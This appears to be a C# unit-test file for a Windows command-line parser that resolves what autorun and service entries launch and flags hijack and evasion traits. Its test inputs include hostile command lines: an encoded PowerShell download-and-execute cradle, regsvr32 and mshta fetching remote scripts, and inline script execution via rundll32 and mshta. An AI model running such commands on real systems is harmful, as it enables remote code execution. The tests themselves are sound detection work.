using System.Text;
using Srv.Core.CommandLines;

namespace Srv.Core.Tests;

public class CommandLineParserTests
{
    private static readonly string[] Files =
    [
        @"C:\Windows\explorer.exe",
        @"C:\Windows\System32\cmd.exe",
        @"C:\Windows\System32\rundll32.exe",
        @"C:\Windows\System32\regsvr32.exe",
        @"C:\Windows\System32\wscript.exe",
        @"C:\Windows\System32\cscript.exe",
        @"C:\Windows\System32\mshta.exe",
        @"C:\Windows\System32\svchost.exe",
        @"C:\Windows\System32\notepad.exe",
        @"C:\Windows\System32\timeout.exe",
        @"C:\Windows\System32\shell32.dll",
        @"C:\Windows\System32\scrobj.dll",
        @"C:\Windows\System32\main.cpl",
        @"C:\Windows\System32\wuaueng.dll",
        @"C:\Windows\System32\drivers\acpi.sys",
        @"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
        @"C:\Program Files\My App\app.exe",
        @"C:\Program Files\PowerShell\7\pwsh.exe",
        @"C:\Program Files (x86)\Some Dir\helper.dll",
        @"C:\Tools\agent.exe",
        @"C:\ProgramData\x\job.bat",
        @"C:\Users\alice\AppData\Roaming\evil\x.dll",
        @"C:\Users\alice\AppData\Roaming\upd.vbs",
        @"C:\Users\alice\AppData\Local\Temp\run.ps1",
        @"C:\Users\alice\AppData\Local\Temp\page.hta",
        @"C:\ProgramData\Microsoft\Windows\Start Menu\Programs\Startup\tool.lnk",
    ];

    private static readonly Dictionary<string, string> Env = new(StringComparer.OrdinalIgnoreCase)
    {
        ["SystemRoot"] = @"C:\Windows",
        ["USERPROFILE"] = @"C:\Users\alice",
        ["APPDATA"] = @"C:\Users\alice\AppData\Roaming",
        ["LOCALAPPDATA"] = @"C:\Users\alice\AppData\Local",
        ["TEMP"] = @"C:\Users\alice\AppData\Local\Temp",
        ["ProgramData"] = @"C:\ProgramData",
        ["ProgramFiles"] = @"C:\Program Files",
        ["ProgramFiles(x86)"] = @"C:\Program Files (x86)",
        ["PATH"] = @"%SystemRoot%\system32;%SystemRoot%;%SystemRoot%\System32\WindowsPowerShell\v1.0\;C:\Tools;%NOPE%\bin",
    };

    private static ResolveContext Context(params string[] extra)
    {
        var set = new HashSet<string>(Files.Concat(extra), StringComparer.OrdinalIgnoreCase);
        return new ResolveContext(Env, set.Contains);
    }

    private static ParsedCommand Parse(string command, string? serviceDll = null) =>
        CommandLineParser.Parse(command, Context(), serviceDll);

    private static string Enc(string script) => Convert.ToBase64String(Encoding.Unicode.GetBytes(script));

    private static CommandTarget Single(ParsedCommand p)
    {
        Assert.False(p.Unresolved, p.Reason);
        return Assert.Single(p.Targets);
    }

    // ---- program path -----------------------------------------------------------------------

    [Fact]
    public void Quoted_path_with_arguments()
    {
        var p = Parse(@"""C:\Program Files\My App\app.exe"" --tray -x");
        Assert.Equal(@"C:\Program Files\My App\app.exe", p.Image);
        Assert.Equal(["--tray", "-x"], p.Arguments);
        var t = Single(p);
        Assert.Equal(TargetKind.Executable, t.Kind);
        Assert.True(t.Exists);
        Assert.False(p.Has(CommandFlag.UnquotedPath));
    }

    [Fact]
    public void Unquoted_path_without_spaces()
    {
        var t = Single(Parse(@"C:\Tools\agent.exe /background"));
        Assert.Equal(@"C:\Tools\agent.exe", t.Path);
    }

    [Fact]
    public void Unquoted_path_with_spaces_is_found_and_flagged()
    {
        var p = Parse(@"C:\Program Files\My App\app.exe --tray");
        Assert.Equal(@"C:\Program Files\My App\app.exe", Single(p).Path);
        Assert.True(p.Has(CommandFlag.UnquotedPath));
        Assert.False(p.Has(CommandFlag.UnquotedPathHijacked));
        Assert.Equal([@"C:\Program.exe", @"C:\Program Files\My.exe"], p.HijackCandidates);
        Assert.Equal(["--tray"], p.Arguments);
    }

    [Fact]
    public void Unquoted_path_runs_a_planted_shorter_prefix_first()
    {
        var p = CommandLineParser.Parse(@"C:\Program Files\My App\app.exe", Context(@"C:\Program.exe"));
        Assert.Equal(@"C:\Program.exe", p.Image);
        Assert.True(p.Has(CommandFlag.UnquotedPath));
        Assert.True(p.Has(CommandFlag.UnquotedPathHijacked));
    }

    [Fact]
    public void Unquoted_path_without_extension_tries_exe_like_windows()
    {
        var p = Parse(@"C:\Program Files\My App\app --tray");
        Assert.Equal(@"C:\Program Files\My App\app.exe", Single(p).Path);
        Assert.True(p.Has(CommandFlag.UnquotedPath));
    }

    [Fact]
    public void Unquoted_path_with_spaces_and_no_file_is_unresolved()
    {
        var p = Parse(@"C:\Gone Folder\thing --flag");
        Assert.True(p.Unresolved);
        Assert.Null(p.Image);
        Assert.Empty(p.Targets);
    }

    [Fact]
    public void Missing_file_with_extension_keeps_the_path()
    {
        var p = Parse(@"C:\Old App\old.exe -min");
        var t = Single(p);
        Assert.Equal(@"C:\Old App\old.exe", t.Path);
        Assert.False(t.Exists);
        Assert.True(p.Has(CommandFlag.TargetMissing));
        Assert.True(p.Has(CommandFlag.UnquotedPath));
    }

    [Theory]
    [InlineData("notepad.exe", @"C:\Windows\System32\notepad.exe")]
    [InlineData("notepad", @"C:\Windows\System32\notepad.exe")]
    [InlineData("NOTEPAD.EXE C:\\x.txt", @"C:\Windows\System32\notepad.exe")]
    [InlineData("explorer.exe", @"C:\Windows\explorer.exe")]
    [InlineData("agent", @"C:\Tools\agent.exe")]
    public void Bare_names_follow_the_search_order(string command, string expected)
    {
        Assert.Equal(expected, Single(Parse(command)).Path, ignoreCase: true);
    }

    [Fact]
    public void Bare_name_found_nowhere_is_unresolved()
    {
        var p = Parse("nosuchtool.exe -run");
        Assert.True(p.Unresolved);
        var t = Assert.Single(p.Targets);
        Assert.Null(t.Path);
        Assert.Equal("nosuchtool.exe", t.Name);
    }

    [Fact]
    public void Variables_are_expanded_for_the_target_user()
    {
        var t = Single(Parse(@"""%ProgramFiles%\My App\app.exe"""));
        Assert.Equal(@"C:\Program Files\My App\app.exe", t.Path);
    }

    [Fact]
    public void Variables_are_case_insensitive()
    {
        Assert.Equal(@"C:\Users\alice\AppData\Roaming\evil\x.dll", Single(Parse(@"rundll32 %appdata%\evil\x.dll,Go")).Path);
    }

    [Fact]
    public void Unknown_variable_is_unresolved()
    {
        var p = Parse(@"%UNKNOWNVAR%\bin\tool.exe");
        Assert.True(p.Unresolved);
        Assert.True(p.Has(CommandFlag.UnexpandedVariable));
    }

    [Fact]
    public void Nt_path_prefix_is_removed()
    {
        Assert.Equal(@"C:\Tools\agent.exe", Single(Parse(@"\??\C:\Tools\agent.exe")).Path);
    }

    [Theory]
    [InlineData(@"\SystemRoot\System32\drivers\acpi.sys")]
    [InlineData(@"System32\drivers\acpi.sys")]
    [InlineData(@"system32\DRIVERS\ACPI.SYS")]
    public void Driver_image_paths(string imagePath)
    {
        var t = Single(Parse(imagePath));
        Assert.Equal(TargetKind.Driver, t.Kind);
        Assert.Equal(@"C:\Windows\System32\drivers\acpi.sys", t.Path, ignoreCase: true);
        Assert.True(t.Exists);
    }

    [Fact]
    public void Unc_path_is_remote()
    {
        var p = Parse(@"\\fileserver\share\tool.exe /quiet");
        Assert.Equal(@"\\fileserver\share\tool.exe", Single(p).Path);
        Assert.True(p.Has(CommandFlag.RemoteTarget));
    }

    [Theory]
    [InlineData("")]
    [InlineData("   ")]
    [InlineData("\"\"")]
    public void Empty_is_unresolved(string command)
    {
        Assert.True(Parse(command).Unresolved);
    }

    [Fact]
    public void Script_run_directly_is_a_script()
    {
        var t = Single(Parse(@"""%TEMP%\run.ps1"""));
        Assert.Equal(TargetKind.Script, t.Kind);
        Assert.Equal(@"C:\Users\alice\AppData\Local\Temp\run.ps1", t.Path);
    }

    [Fact]
    public void Shortcut_in_startup_folder()
    {
        var t = Single(Parse(@"C:\ProgramData\Microsoft\Windows\Start Menu\Programs\Startup\tool.lnk"));
        Assert.Equal(TargetKind.Shortcut, t.Kind);
        Assert.True(t.Exists);
    }

    // ---- argument splitting -------------------------------------------------------------------

    [Theory]
    [InlineData(@"a b  c", new[] { "a", "b", "c" })]
    [InlineData(@"""a b"" c", new[] { "a b", "c" })]
    [InlineData(@"a\\\""b", new[] { "a\\\"b" })]
    [InlineData(@"a\\""b c""", new[] { @"a\b c" })]
    [InlineData(@"C:\dir\ ""x""", new[] { @"C:\dir\", "x" })]
    [InlineData(@"""a """" b""", new[] { @"a "" b" })]
    public void Splits_arguments_like_the_c_runtime(string text, string[] expected)
    {
        Assert.Equal(expected, CommandLineParser.SplitArguments(text));
    }

    // ---- cmd -----------------------------------------------------------------------------------

    [Fact]
    public void Cmd_c_runs_a_batch_file()
    {
        var p = Parse(@"cmd.exe /c C:\ProgramData\x\job.bat");
        var t = Single(p);
        Assert.Equal(@"C:\ProgramData\x\job.bat", t.Path);
        Assert.Equal(TargetKind.Script, t.Kind);
        Assert.Equal("cmd.exe", t.Via);
        Assert.Equal(@"C:\Windows\System32\cmd.exe", p.Image);
    }

    [Fact]
    public void Cmd_start_skips_the_title()
    {
        var t = Single(Parse(@"cmd /c start """" ""C:\Program Files\My App\app.exe"" --min"));
        Assert.Equal(@"C:\Program Files\My App\app.exe", t.Path);
    }

    [Fact]
    public void Cmd_start_skips_switches()
    {
        var t = Single(Parse(@"cmd /c start /min /d C:\Tools agent.exe"));
        Assert.Equal(@"C:\Tools\agent.exe", t.Path);
    }

    [Fact]
    public void Cmd_strips_outer_quotes_around_a_quoted_program()
    {
        var t = Single(Parse(@"cmd /c """"C:\Program Files\My App\app.exe"" -x"""));
        Assert.Equal(@"C:\Program Files\My App\app.exe", t.Path);
    }

    [Fact]
    public void Cmd_strips_quotes_around_a_whole_command()
    {
        var t = Single(Parse(@"cmd /c ""notepad.exe C:\notes.txt"""));
        Assert.Equal(@"C:\Windows\System32\notepad.exe", t.Path);
    }

    [Fact]
    public void Cmd_switches_before_c()
    {
        Assert.Equal(@"C:\Windows\System32\notepad.exe", Single(Parse(@"cmd /q /d /v:on /c notepad")).Path);
    }

    [Fact]
    public void Cmd_glued_switch()
    {
        Assert.Equal(@"C:\Windows\System32\notepad.exe", Single(Parse(@"cmd.exe /c""notepad""")).Path);
    }

    [Fact]
    public void Cmd_with_only_builtins_runs_cmd_itself()
    {
        var t = Single(Parse(@"cmd /c echo hello > nul"));
        Assert.Equal(@"C:\Windows\System32\cmd.exe", t.Path);
    }

    [Fact]
    public void Cmd_without_c_runs_cmd_itself()
    {
        Assert.Equal(@"C:\Windows\System32\cmd.exe", Single(Parse(@"C:\Windows\System32\cmd.exe")).Path);
    }

    [Fact]
    public void Cmd_chain_yields_every_program()
    {
        var p = Parse(@"cmd /c notepad & C:\Tools\agent.exe && del C:\x.txt || timeout 5 >nul 2>&1");
        Assert.False(p.Unresolved, p.Reason);
        Assert.Equal(
            [@"C:\Windows\System32\notepad.exe", @"C:\Tools\agent.exe", @"C:\Windows\System32\timeout.exe"],
            p.Targets.Select(t => t.Path));
    }

    [Fact]
    public void Cmd_caret_escapes_the_ampersand()
    {
        var p = Parse(@"cmd /c notepad ^& calc");
        Assert.Equal(@"C:\Windows\System32\notepad.exe", Single(p).Path);
    }

    [Fact]
    public void Cmd_call()
    {
        Assert.Equal(@"C:\ProgramData\x\job.bat", Single(Parse(@"cmd /c call C:\ProgramData\x\job.bat arg1")).Path);
    }

    [Fact]
    public void Cmd_redirect_target_is_not_a_program()
    {
        var p = Parse(@"cmd /c C:\Tools\agent.exe >C:\Tools\log.txt 2>&1");
        Assert.Equal(@"C:\Tools\agent.exe", Single(p).Path);
    }

    [Fact]
    public void Cmd_nested_powershell_records_the_chain()
    {
        var p = Parse($@"cmd /c powershell -nop -w hidden -enc {Enc("Write-Host hi")}");
        var t = Single(p);
        Assert.Equal(TargetKind.Inline, t.Kind);
        Assert.Equal("Write-Host hi", t.Script);
        Assert.Equal("cmd.exe > powershell.exe", t.Via);
        Assert.True(p.Has(CommandFlag.HiddenWindow));
        Assert.True(p.Has(CommandFlag.EncodedCommand));
    }

    [Fact]
    public void Too_deep_nesting_is_unresolved()
    {
        var p = Parse(string.Concat(Enumerable.Repeat("cmd /c ", 10)) + "notepad");
        Assert.True(p.Unresolved);
        Assert.Contains("deep", p.Reason);
    }

    // ---- PowerShell ----------------------------------------------------------------------------

    [Theory]
    [InlineData(@"powershell.exe -File ""%TEMP%\run.ps1"" -Arg 1")]
    [InlineData(@"powershell -f %TEMP%\run.ps1")]
    [InlineData(@"powershell -NoProfile -NonInteractive -ExecutionPolicy Bypass -File C:\Users\alice\AppData\Local\Temp\run.ps1")]
    [InlineData(@"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe -nop -ep bypass -fil %TEMP%\run.ps1")]
    [InlineData(@"powershell -c ""& 'C:\Users\alice\AppData\Local\Temp\run.ps1'""")]
    [InlineData(@"powershell -Command C:\Users\alice\AppData\Local\Temp\run.ps1 -x")]
    public void PowerShell_script_files(string command)
    {
        var t = Single(Parse(command));
        Assert.Equal(TargetKind.Script, t.Kind);
        Assert.Equal(@"C:\Users\alice\AppData\Local\Temp\run.ps1", t.Path);
        Assert.Equal("powershell.exe", t.Via);
    }

    [Theory]
    [InlineData("-enc")]
    [InlineData("-e")]
    [InlineData("-ec")]
    [InlineData("-EncodedCommand")]
    [InlineData("-encodedc")]
    [InlineData("/enc")]
    [InlineData("\u2013enc")]
    public void PowerShell_encoded_command_is_decoded(string parameter)
    {
        var p = Parse($"powershell {parameter} {Enc("IEX (New-Object Net.WebClient).DownloadString('http://x/a')")}");
        var t = Single(p);
        Assert.Equal(TargetKind.Inline, t.Kind);
        Assert.Contains("DownloadString", t.Script);
        Assert.True(p.Has(CommandFlag.EncodedCommand));
    }

    [Fact]
    public void PowerShell_bad_encoded_command_is_unresolved()
    {
        var p = Parse("powershell -enc not*base64");
        Assert.True(p.Unresolved);
        Assert.True(p.Has(CommandFlag.DecodeFailed));
    }

    [Fact]
    public void PowerShell_hidden_window_and_bypass_flags()
    {
        var p = Parse(@"powershell -WindowStyle Hidden -ExecutionPolicy Unrestricted -File %TEMP%\run.ps1");
        Assert.True(p.Has(CommandFlag.HiddenWindow));
        Assert.True(p.Has(CommandFlag.ExecutionPolicyBypass));
    }

    [Fact]
    public void PowerShell_colon_parameter_value()
    {
        var p = Parse(@"powershell -WindowStyle:Hidden -Command Get-Date");
        Assert.True(p.Has(CommandFlag.HiddenWindow));
        Assert.Equal("Get-Date", Single(p).Script);
    }

    [Fact]
    public void PowerShell_inline_command()
    {
        var t = Single(Parse(@"powershell.exe -NoProfile -Command ""Get-Process | Stop-Process"""));
        Assert.Equal(TargetKind.Inline, t.Kind);
        Assert.Equal("Get-Process | Stop-Process", t.Script);
    }

    [Fact]
    public void Windows_PowerShell_positional_argument_is_a_command()
    {
        var t = Single(Parse(@"powershell Start-Sleep 5"));
        Assert.Equal(TargetKind.Inline, t.Kind);
        Assert.Equal("Start-Sleep 5", t.Script);
    }

    [Fact]
    public void Pwsh_positional_argument_is_a_file()
    {
        var p = Parse(@"""C:\Program Files\PowerShell\7\pwsh.exe"" -NoLogo C:\Users\alice\AppData\Local\Temp\run.ps1");
        var t = Single(p);
        Assert.Equal(TargetKind.Script, t.Kind);
        Assert.Equal("pwsh.exe", t.Via);
    }

    [Fact]
    public void PowerShell_without_arguments_runs_itself()
    {
        Assert.Equal(@"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe", Single(Parse("powershell")).Path);
    }

    // ---- rundll32 / regsvr32 -------------------------------------------------------------------

    [Fact]
    public void Rundll32_dll_and_entry_point()
    {
        var t = Single(Parse(@"rundll32.exe C:\Users\alice\AppData\Roaming\evil\x.dll,StartW"));
        Assert.Equal(TargetKind.Library, t.Kind);
        Assert.Equal(@"C:\Users\alice\AppData\Roaming\evil\x.dll", t.Path);
        Assert.Equal("StartW", t.EntryPoint);
        Assert.Equal("rundll32.exe", t.Via);
    }

    [Fact]
    public void Rundll32_quoted_dll_with_ordinal()
    {
        var t = Single(Parse(@"rundll32 ""C:\Program Files (x86)\Some Dir\helper.dll"",#1 arg"));
        Assert.Equal(@"C:\Program Files (x86)\Some Dir\helper.dll", t.Path);
        Assert.Equal("#1", t.EntryPoint);
    }

    [Fact]
    public void Rundll32_bare_dll_without_extension()
    {
        var t = Single(Parse(@"rundll32 shell32,ShellExec_RunDLL C:\Tools\agent.exe"));
        Assert.Equal(@"C:\Windows\System32\shell32.dll", t.Path);
    }

    [Fact]
    public void Rundll32_control_panel_item()
    {
        var p = Parse(@"rundll32.exe shell32.dll,Control_RunDLL main.cpl,,1");
        Assert.False(p.Unresolved, p.Reason);
        Assert.Equal([@"C:\Windows\System32\shell32.dll", @"C:\Windows\System32\main.cpl"], p.Targets.Select(t => t.Path));
    }

    [Fact]
    public void Rundll32_javascript_is_inline()
    {
        var p = Parse(@"rundll32.exe javascript:""\..\mshtml,RunHTMLApplication "";alert('x')");
        Assert.Equal(TargetKind.Inline, Single(p).Kind);
    }

    [Fact]
    public void Rundll32_missing_dll()
    {
        var p = Parse(@"rundll32 C:\Users\alice\AppData\Roaming\gone.dll,Run");
        var t = Single(p);
        Assert.False(t.Exists);
        Assert.True(p.Has(CommandFlag.TargetMissing));
    }

    [Fact]
    public void Regsvr32_silent_dll()
    {
        var t = Single(Parse(@"regsvr32.exe /s ""%APPDATA%\evil\x.dll"""));
        Assert.Equal(@"C:\Users\alice\AppData\Roaming\evil\x.dll", t.Path);
        Assert.Equal("regsvr32.exe", t.Via);
    }

    [Fact]
    public void Regsvr32_remote_scriptlet()
    {
        var p = Parse(@"regsvr32 /s /n /u /i:http://example.test/a.sct scrobj.dll");
        Assert.True(p.Has(CommandFlag.RemoteTarget));
        Assert.Contains(p.Targets, t => t.Kind == TargetKind.Url && t.Name == "http://example.test/a.sct");
        Assert.Contains(p.Targets, t => t.Path == @"C:\Windows\System32\scrobj.dll");
        Assert.False(p.Unresolved, p.Reason);
    }

    [Theory]
    [InlineData(@"regsvr32.exe /s /n /i:U shell32.dll", @"C:\Windows\System32\shell32.dll")]
    [InlineData(@"%SystemRoot%\system32\regsvr32.exe /s /n /i:/UserInstall %SystemRoot%\system32\shell32.dll", @"C:\Windows\System32\shell32.dll")]
    public void Regsvr32_install_text_is_not_the_target(string command, string dll)
    {
        var p = Parse(command);
        Assert.Equal(dll, p.Targets.Select(t => t.Path).FirstOrDefault(x => x is not null), ignoreCase: true);
        Assert.False(p.Unresolved, p.Reason);
    }

    [Fact]
    public void Regsvr32_without_dll_is_unresolved()
    {
        Assert.True(Parse("regsvr32 /s").Unresolved);
    }

    // ---- wscript / cscript / mshta / svchost ----------------------------------------------------

    [Theory]
    [InlineData(@"wscript.exe //B //Nologo ""%APPDATA%\upd.vbs""")]
    [InlineData(@"cscript //E:vbscript C:\Users\alice\AppData\Roaming\upd.vbs arg")]
    [InlineData(@"C:\Windows\System32\WScript.exe ""C:\Users\alice\AppData\Roaming\upd.vbs""")]
    public void Windows_script_host(string command)
    {
        var t = Single(Parse(command));
        Assert.Equal(TargetKind.Script, t.Kind);
        Assert.Equal(@"C:\Users\alice\AppData\Roaming\upd.vbs", t.Path);
    }

    [Fact]
    public void Mshta_url_is_remote()
    {
        var p = Parse(@"mshta http://example.test/a.hta");
        Assert.Equal(TargetKind.Url, Single(p).Kind);
        Assert.True(p.Has(CommandFlag.RemoteTarget));
    }

    [Fact]
    public void Mshta_inline_vbscript()
    {
        var t = Single(Parse(@"mshta vbscript:Execute(""CreateObject(""""WScript.Shell"""").Run """"calc"""""")(window.close)"));
        Assert.Equal(TargetKind.Inline, t.Kind);
        Assert.StartsWith("vbscript:", t.Script);
    }

    [Fact]
    public void Mshta_local_file()
    {
        var t = Single(Parse(@"mshta.exe ""%TEMP%\page.hta"""));
        Assert.Equal(@"C:\Users\alice\AppData\Local\Temp\page.hta", t.Path);
        Assert.Equal(TargetKind.Script, t.Kind);
    }

    [Fact]
    public void Svchost_service_uses_its_service_dll()
    {
        var p = Parse(@"%SystemRoot%\system32\svchost.exe -k netsvcs -p", serviceDll: @"%SystemRoot%\System32\wuaueng.dll");
        var t = Single(p);
        Assert.Equal(@"C:\Windows\System32\wuaueng.dll", t.Path);
        Assert.Equal(TargetKind.Library, t.Kind);
        Assert.Equal("svchost.exe", t.Via);
    }

    [Fact]
    public void Svchost_without_service_dll_is_unresolved()
    {
        var p = Parse(@"C:\Windows\system32\svchost.exe -k LocalService");
        Assert.True(p.Unresolved);
        Assert.True(p.Has(CommandFlag.SvchostWithoutServiceDll));
        Assert.Empty(p.Targets);
    }

    // ---- helpers -------------------------------------------------------------------------------

    [Theory]
    [InlineData(@"\\?\C:\a\b.exe", @"C:\a\b.exe")]
    [InlineData(@"\\?\UNC\srv\share\b.exe", @"\\srv\share\b.exe")]
    [InlineData(@"C:\a\.\b\..\c.exe", @"C:\a\c.exe")]
    [InlineData(@"C:/a/b.exe", @"C:\a\b.exe")]
    [InlineData(@"\SystemRoot\x.exe", @"C:\Windows\x.exe")]
    public void Normalizes_paths(string path, string expected)
    {
        Assert.Equal(expected, WinPath.Normalize(path, @"C:\Windows"));
    }

    [Fact]
    public void Expand_keeps_unknown_variables_and_reports_them()
    {
        var ctx = Context();
        Assert.Equal(@"C:\Users\alice\%NOPE%\x", ctx.Expand(@"%USERPROFILE%\%NOPE%\x", out var complete));
        Assert.False(complete);
        Assert.Equal("100% sure", ctx.Expand("100% sure", out complete));
        Assert.True(complete);
    }

    [Fact]
    public void Search_paths_come_from_the_users_path()
    {
        var ctx = Context();
        Assert.Equal(
            [@"C:\Windows\System32", @"C:\Windows\System", @"C:\Windows", @"C:\Windows\System32\WindowsPowerShell\v1.0", @"C:\Tools"],
            ctx.SearchPaths);
    }
}
